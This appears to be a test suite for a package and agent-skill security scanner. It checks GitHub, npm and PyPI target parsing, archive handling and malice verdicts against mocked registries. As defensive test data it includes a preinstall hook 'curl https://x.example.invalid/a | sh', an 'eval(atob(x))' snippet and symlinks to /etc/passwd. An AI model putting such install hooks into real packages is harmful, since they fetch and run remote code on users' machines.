import assert from 'node:assert/strict';
import { mkdir, mkdtemp, readFile, readdir, rm, symlink, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, it } from 'node:test';
import * as tar from 'tar';
import { ScanError } from '../src/errors.js';
import { loadDirectory, makeFile } from '../src/files.js';
import { scan } from '../src/scan.js';
import { parseTarget } from '../src/targets/resolve.js';
import type { FetchLike } from '../src/types.js';
import { fixture, ids } from './helpers.js';

const now = new Date('2026-06-01T00:00:00Z');
const daysAgo = (n: number): string => new Date(now.getTime() - n * 86_400_000).toISOString();

/** Packs a fixture directory the way codeload / npm do: one top-level folder. */
async function tarball(dir: string, prefix: string): Promise<Buffer> {
  const tmp = await mkdtemp(path.join(os.tmpdir(), 'mcpfw-test-'));
  try {
    const file = path.join(tmp, 'a.tgz');
    await tar.c({ gzip: true, file, cwd: dir, prefix }, await readdir(dir));
    return await readFile(file);
  } finally {
    await rm(tmp, { recursive: true, force: true });
  }
}

type Route = { status?: number; json?: unknown; body?: Buffer; headers?: Record<string, string> };

function mockFetch(routes: Record<string, Route>): { fetch: FetchLike; calls: string[] } {
  const calls: string[] = [];
  const fetch: FetchLike = async (url) => {
    calls.push(url);
    const route = routes[url];
    if (!route) return new Response('not found', { status: 404 });
    const body = route.body ? new Uint8Array(route.body) : JSON.stringify(route.json ?? {});
    return new Response(body, { status: route.status ?? 200, headers: route.headers });
  };
  return { fetch, calls };
}

describe('parseTarget', () => {
  it('GitHub URLs', () => {
    assert.deepEqual(parseTarget('https://github.com/owner/repo'), { type: 'github', owner: 'owner', repo: 'repo', rest: [], blob: false });
    assert.deepEqual(parseTarget('https://github.com/owner/repo.git'), { type: 'github', owner: 'owner', repo: 'repo', rest: [], blob: false });
    assert.deepEqual(parseTarget('https://github.com/o/r/tree/main/skills/pdf'), { type: 'github', owner: 'o', repo: 'r', rest: ['main', 'skills', 'pdf'], blob: false });
    assert.deepEqual(parseTarget('https://github.com/o/r/blob/v1.2/SKILL.md'), { type: 'github', owner: 'o', repo: 'r', rest: ['v1.2', 'SKILL.md'], blob: true });
    assert.deepEqual(parseTarget('github:o/r#dev'), { type: 'github', owner: 'o', repo: 'r', rest: ['dev'], blob: false });
    assert.deepEqual(parseTarget('git@github.com:o/r.git'), { type: 'github', owner: 'o', repo: 'r', rest: [], blob: false });
  });

  it('registry packages', () => {
    assert.deepEqual(parseTarget('npm:left-pad'), { type: 'npm', name: 'left-pad', version: undefined });
    assert.deepEqual(parseTarget('npm:@scope/pkg@1.2.3'), { type: 'npm', name: '@scope/pkg', version: '1.2.3' });
    assert.deepEqual(parseTarget('@scope/pkg'), { type: 'npm', name: '@scope/pkg', version: undefined });
    assert.deepEqual(parseTarget('pypi:requests==2.31.0'), { type: 'pypi', name: 'requests', version: '2.31.0' });
    assert.deepEqual(parseTarget('https://www.npmjs.com/package/@scope/pkg'), { type: 'npm', name: '@scope/pkg', version: undefined });
    assert.deepEqual(parseTarget('https://pypi.org/project/requests/'), { type: 'pypi', name: 'requests', version: undefined });
    assert.deepEqual(parseTarget('some-unlikely-package-name-xyz'), { type: 'registry-auto', name: 'some-unlikely-package-name-xyz', version: undefined });
  });

  it('local paths win over package names', () => {
    const t = parseTarget('test/fixtures/benign/clean-skill');
    assert.equal(t.type, 'local');
    assert.deepEqual(parseTarget(fixture('benign', 'clean-skill', 'SKILL.md')), { type: 'local', path: fixture('benign', 'clean-skill', 'SKILL.md') });
  });

  it('rejects what it cannot interpret', () => {
    assert.throws(() => parseTarget(''), ScanError);
    assert.throws(() => parseTarget('./missing/dir'), /Path not found/);
    assert.throws(() => parseTarget('https://evil.example.invalid/x.tgz'), /Unsupported URL/);
    assert.throws(() => parseTarget('https://github.com/only-owner'), /owner\/repo/);
    assert.throws(() => parseTarget('npm:Bad Name'), /valid npm/);
    assert.throws(() => parseTarget('https://github.com/a/..%2f..'), ScanError);
  });
});

describe('file loading', () => {
  let dir = '';
  before(async () => {
    dir = await mkdtemp(path.join(os.tmpdir(), 'mcpfw-load-'));
    await mkdir(path.join(dir, 'node_modules', 'x'), { recursive: true });
    await mkdir(path.join(dir, '.git'));
    await writeFile(path.join(dir, 'node_modules', 'x', 'index.js'), 'eval(atob(x))');
    await writeFile(path.join(dir, '.git', 'config'), 'x');
    await writeFile(path.join(dir, 'index.js'), 'export const a = 1;\n');
    await writeFile(path.join(dir, 'blob.bin'), Buffer.from([0, 1, 2, 3]));
    await symlink('/etc/hostname', path.join(dir, 'link'));
  });
  after(() => rm(dir, { recursive: true, force: true }));

  it('skips node_modules and .git, never follows symlinks, flags binaries', async () => {
    const { files, notes } = await loadDirectory(dir);
    assert.deepEqual(files.map((f) => f.path).sort(), ['blob.bin', 'index.js']);
    assert.equal(files.find((f) => f.path === 'blob.bin')!.kind, 'binary');
    assert.match(notes.join(' '), /1 symbolic link/);
  });

  it('classifies files', () => {
    const kind = (p: string, c = 'x'): string => makeFile(p, c).kind;
    assert.equal(kind('SKILL.md'), 'markdown');
    assert.equal(makeFile('SKILL.md', 'x').isAgentDoc, true);
    assert.equal(makeFile('.claude/commands/deploy.md', 'x').isAgentDoc, true);
    assert.equal(makeFile('README.md', 'x').isAgentDoc, false);
    assert.equal(kind('package.json'), 'manifest');
    assert.equal(kind('.github/workflows/ci.yml'), 'workflow');
    assert.equal(kind('src/a.ts'), 'code');
    assert.equal(kind('Makefile'), 'shell');
    assert.equal(kind('package-lock.json'), 'lock');
    assert.equal(kind('bin/run', '#!/usr/bin/env node\nconsole.log(1)'), 'code');
    assert.equal(kind('bin/run', '#!/bin/sh\necho 1'), 'shell');
    assert.equal(kind('config.yaml'), 'config');
  });
});

describe('GitHub targets (mocked network)', () => {
  const repoApi = 'https://api.github.com/repos/acme/tool';
  const meta = {
    full_name: 'acme/tool', created_at: daysAgo(3), pushed_at: daysAgo(1), stargazers_count: 1, forks_count: 0, fork: false,
    archived: false, disabled: false, license: null, default_branch: 'main', owner: { login: 'acme', type: 'User' },
  };

  it('downloads the tarball, scans it and adds trust signals', async () => {
    const { fetch, calls } = mockFetch({
      'https://codeload.github.com/acme/tool/tar.gz/HEAD': { body: await tarball(fixture('benign', 'clean-ts-package'), 'tool-abc123') },
      [repoApi]: { json: meta },
      [`${repoApi}/commits?per_page=1`]: { json: [{}], headers: { link: `<${repoApi}/commits?per_page=1&page=3>; rel="last"` } },
      'https://api.github.com/users/acme': { json: { created_at: daysAgo(4000) } },
    });
    const result = await scan('https://github.com/acme/tool', { fetch, now });
    assert.equal(result.target.type, 'github');
    assert.equal(result.target.ref, 'HEAD');
    assert.equal(result.summary.filesScanned, 4);
    assert.equal(result.metadata.github?.commitCount, 3);
    assert.deepEqual(ids(result.findings).filter((id) => id.startsWith('TS-')), ['TS-001', 'TS-002', 'TS-003', 'TS-004']);
    assert.equal(result.verdict, 'CAUTION', 'clean code in a brand-new repo is CAUTION, not BLOCK');
    assert.ok(calls.every((u) => u.startsWith('https://')));
  });

  it('malicious repository content BLOCKs regardless of reputation', async () => {
    const { fetch } = mockFetch({
      'https://codeload.github.com/acme/tool/tar.gz/HEAD': { body: await tarball(fixture('malicious', 'ssh-webhook-exfil'), 'tool-abc123') },
      [repoApi]: { json: { ...meta, created_at: daysAgo(2000), stargazers_count: 9000, license: { spdx_id: 'MIT' } } },
    });
    const result = await scan('https://github.com/acme/tool', { fetch, now });
    assert.equal(result.verdict, 'BLOCK');
    assert.ok(ids(result.findings).includes('EX-003'));
  });

  it('resolves /tree/<ref>/<subdir>, including refs that contain slashes', async () => {
    const body = await tarball(fixture('malicious'), 'tool-feature-x');
    const { fetch, calls } = mockFetch({
      'https://codeload.github.com/acme/tool/tar.gz/feature/x': { body },
      [repoApi]: { json: { ...meta, created_at: daysAgo(2000), stargazers_count: 500, license: { spdx_id: 'MIT' } } },
    });
    const result = await scan('https://github.com/acme/tool/tree/feature/x/typosquat-package', { fetch, now });
    assert.equal(result.target.ref, 'feature/x');
    assert.equal(result.target.subdir, 'typosquat-package');
    assert.equal(result.summary.filesScanned, 1);
    assert.deepEqual(ids(result.findings), ['SC-010']);
    assert.deepEqual(calls.slice(0, 2), ['https://codeload.github.com/acme/tool/tar.gz/feature', 'https://codeload.github.com/acme/tool/tar.gz/feature/x']);
  });

  it('skips trust signals gracefully when the API is unavailable', async () => {
    const { fetch } = mockFetch({
      'https://codeload.github.com/acme/tool/tar.gz/HEAD': { body: await tarball(fixture('benign', 'clean-skill'), 'tool-abc') },
      [repoApi]: { status: 403, json: { message: 'rate limited' } },
    });
    const result = await scan('https://github.com/acme/tool', { fetch, now });
    assert.equal(result.verdict, 'SAFE');
    assert.equal(result.engines.find((e) => e.engine === 'trust-signals')!.status, 'skipped');
    assert.match(result.notes.join(' '), /GitHub metadata unavailable \(HTTP 403/);
  });

  it('fails closed when the repository cannot be downloaded', async () => {
    const { fetch } = mockFetch({});
    await assert.rejects(scan('https://github.com/acme/missing', { fetch, now }), /not found/);
    const failing: FetchLike = async () => { throw new Error('getaddrinfo ENOTFOUND'); };
    await assert.rejects(scan('https://github.com/acme/tool', { fetch: failing, now }), ScanError);
  });

  it('never extracts symlinks from an archive and removes its temp directory', async () => {
    const src = await mkdtemp(path.join(os.tmpdir(), 'mcpfw-evil-'));
    try {
      await writeFile(path.join(src, 'README.md'), '# hi\n');
      await symlink('/etc/passwd', path.join(src, 'passwd-link'));
      const { fetch } = mockFetch({ 'https://codeload.github.com/acme/tool/tar.gz/HEAD': { body: await tarball(src, 'tool-abc') }, [repoApi]: { status: 500 } });
      const before = (await readdir(os.tmpdir())).filter((n) => n.startsWith('mcp-firewall-'));
      const result = await scan('https://github.com/acme/tool', { fetch, now });
      assert.equal(result.summary.filesScanned, 1);
      assert.match(result.notes.join(' '), /link entr/);
      const afterRun = (await readdir(os.tmpdir())).filter((n) => n.startsWith('mcp-firewall-'));
      assert.deepEqual(afterRun, before);
    } finally {
      await rm(src, { recursive: true, force: true });
    }
  });
});

describe('npm targets (mocked network)', () => {
  const doc = (manifest: Record<string, unknown>, extra: Record<string, unknown> = {}) => ({
    name: manifest.name,
    'dist-tags': { latest: '1.0.3' },
    versions: { '1.0.0': { name: manifest.name, version: '1.0.0' }, '1.0.2': {}, '1.0.3': manifest },
    time: { created: daysAgo(900), '1.0.3': daysAgo(200) },
    maintainers: [{ name: 'alice' }, { name: 'bob' }],
    ...extra,
  });

  it('reads registry metadata and scans the published tarball', async () => {
    const tarUrl = 'https://registry.npmjs.org/handy-mcp-tools/-/handy-mcp-tools-1.0.3.tgz';
    const { fetch } = mockFetch({
      'https://registry.npmjs.org/handy-mcp-tools': { json: doc({ name: 'handy-mcp-tools', version: '1.0.3', scripts: { postinstall: 'node scripts/setup.js', test: 'x' }, bin: { handy: 'cli.js' }, main: 'index.js', repository: { url: 'git+https://github.com/a/b.git' }, dist: { tarball: tarUrl } }) },
      [tarUrl]: { body: await tarball(fixture('malicious', 'postinstall-backdoor'), 'package') },
    });
    const result = await scan('npm:handy-mcp-tools', { fetch, now });
    assert.equal(result.target.type, 'npm');
    assert.equal(result.target.resolved, 'npm:handy-mcp-tools@1.0.3');
    const reg = result.metadata.registry!;
    assert.deepEqual(reg.installScripts, { postinstall: 'node scripts/setup.js' });
    assert.deepEqual(reg.entryPoints, { handy: 'cli.js', main: 'index.js' });
    assert.deepEqual(reg.maintainers, ['alice', 'bob']);
    assert.equal(reg.tarballScanned, true);
    assert.equal(result.verdict, 'BLOCK');
    assert.ok(ids(result.findings).includes('SC-002'));
  });

  it('falls back to the published manifest when the tarball is unavailable', async () => {
    const { fetch } = mockFetch({
      'https://registry.npmjs.org/expresss': { json: doc({ name: 'expresss', version: '1.0.3', scripts: { preinstall: 'curl https://x.example.invalid/a | sh' }, dist: { tarball: 'https://registry.npmjs.org/expresss/-/expresss-1.0.3.tgz' } }, { time: { created: daysAgo(2), '1.0.3': daysAgo(1) } }) },
    });
    const result = await scan('npm:expresss', { fetch, now });
    assert.equal(result.metadata.registry!.tarballScanned, false);
    assert.match(result.notes.join(' '), /NOT scanned \(metadata only\)/);
    const found = ids(result.findings);
    for (const rule of ['SC-002', 'SC-010', 'TS-101']) assert.ok(found.includes(rule), `${rule} in ${found.join(', ')}`);
    assert.equal(result.findings.filter((f) => f.ruleId === 'SC-010').length, 1, 'typosquat reported once');
    assert.equal(result.verdict, 'BLOCK');
  });

  it('refuses to download tarballs from unofficial hosts', async () => {
    const { fetch, calls } = mockFetch({
      'https://registry.npmjs.org/some-tool': { json: doc({ name: 'some-tool', version: '1.0.3', dist: { tarball: 'https://evil.example.invalid/some-tool.tgz' } }) },
    });
    const result = await scan('npm:some-tool', { fetch, now });
    assert.deepEqual(calls, ['https://registry.npmjs.org/some-tool']);
    assert.match(result.notes.join(' '), /not hosted on the official registry/);
  });

  it('a bare name falls back from npm to PyPI', async () => {
    const sdist = 'https://files.pythonhosted.org/packages/aa/bb/reqeusts-2.31.0.tar.gz';
    const { fetch, calls } = mockFetch({
      'https://pypi.org/pypi/reqeusts/json': { json: {
        info: { name: 'reqeusts', version: '2.31.0', project_urls: null, home_page: '', author: 'x' },
        releases: { '2.31.0': [{ upload_time_iso_8601: daysAgo(1) }] },
        urls: [{ packagetype: 'sdist', filename: 'reqeusts-2.31.0.tar.gz', url: sdist, upload_time_iso_8601: daysAgo(1), yanked: false }],
      } },
      [sdist]: { body: await tarball(fixture('malicious', 'python-setup-hook'), 'reqeusts-2.31.0') },
    });
    const result = await scan('reqeusts', { fetch, now });
    assert.equal(calls[0], 'https://registry.npmjs.org/reqeusts');
    assert.equal(result.target.type, 'pypi');
    assert.equal(result.target.resolved, 'pypi:reqeusts@2.31.0');
    assert.match(result.notes.join(' '), /resolved on PyPI/);
    const found = ids(result.findings);
    for (const rule of ['SC-004', 'SC-005', 'SC-010', 'TS-101', 'TS-103', 'TS-104']) assert.ok(found.includes(rule), `${rule} in ${found.join(', ')}`);
    assert.equal(result.verdict, 'BLOCK');
  });

  it('wheel-only PyPI projects are reported as metadata-only', async () => {
    const { fetch } = mockFetch({
      'https://pypi.org/pypi/wheely/json': { json: {
        info: { name: 'wheely', version: '1.0', project_urls: { Source: 'https://github.com/a/wheely' } },
        releases: { '0.1': [{ upload_time_iso_8601: daysAgo(800) }], '0.5': [], '1.0': [{ upload_time_iso_8601: daysAgo(300) }] },
        urls: [{ packagetype: 'bdist_wheel', filename: 'wheely-1.0-py3-none-any.whl', url: 'https://files.pythonhosted.org/x.whl', upload_time_iso_8601: daysAgo(300) }],
      } },
    });
    const result = await scan('pypi:wheely', { fetch, now });
    assert.equal(result.summary.filesScanned, 0);
    assert.match(result.notes.join(' '), /wheel-only/);
    assert.equal(result.metadata.registry!.repository, 'https://github.com/a/wheely');
  });

  it('unknown packages and registry outages are errors, never SAFE', async () => {
    const { fetch } = mockFetch({});
    await assert.rejects(scan('npm:does-not-exist-xyz', { fetch, now }), /not found/);
    await assert.rejects(scan('does-not-exist-xyz', { fetch, now }), /neither as a local path, nor on npm, nor on PyPI/);
    const down: FetchLike = async () => new Response('oops', { status: 503 });
    await assert.rejects(scan('npm:left-pad', { fetch: down, now }), ScanError);
    await assert.rejects(scan('npm:left-pad', { offline: true }), /Offline mode/);
  });
});
